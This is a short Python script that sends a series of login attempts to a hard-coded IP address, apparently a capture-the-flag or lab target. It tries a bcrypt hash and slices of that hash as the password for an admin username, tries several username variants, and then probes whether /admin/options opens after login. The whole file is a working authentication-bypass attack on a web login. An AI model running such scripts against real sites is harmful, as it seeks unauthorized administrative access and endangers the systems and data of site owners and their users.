# -*- coding: utf-8 -*-
"""login: try hash-as-password, truncated hash, partial, and check cookie/redirect."""
import requests, re
B = "http://110.42.47.164:32092"
H = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"
USER = "adm_7f59bf"

CANDS = [
    H, H[7:], H[7:29], H[-22:], H[29:], "7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk",
    "7fPgbkMZgT04ncGAPfYxUu", "7fPgbkMZ",
    "$2y$10$" + "x" * 53,
]

def try_login(u, p, extra=None):
    S = requests.Session(); S.headers.update({"Connection": "close"})
    data = {"user_login": u, "user_pass": p}
    if extra: data.update(extra)
    r = S.post(B + "/login", data=data, timeout=20, allow_redirects=False)
    sc = r.headers.get("Set-Cookie")
    loc = r.headers.get("Location")
    tag = "OK" if (sc or loc or r.status_code in (301, 302, 303)) else "fail"
    print("%-46s %s len=%d cookie=%s loc=%s" % (repr(p)[:46], tag, len(r.content), sc, loc))
    if sc or loc:
        print("   BODY:", re.sub(r"\s+", " ", r.text)[:300])
    return S, r

print("=== hash-as-password")
for p in CANDS:
    try_login(USER, p)

print()
print("=== user variants with hash")
for u in ["adm_7f59bf", "adm", "admin", USER.upper()]:
    try_login(u, H)

print()
print("=== follow redirect check with hash")
S, r = try_login(USER, H)
try:
    r2 = S.get(B + "/admin/options", timeout=20)
    print("  /admin/options after:", r2.status_code, r2.text[:150])
except Exception as e:
    print("  exc", e)
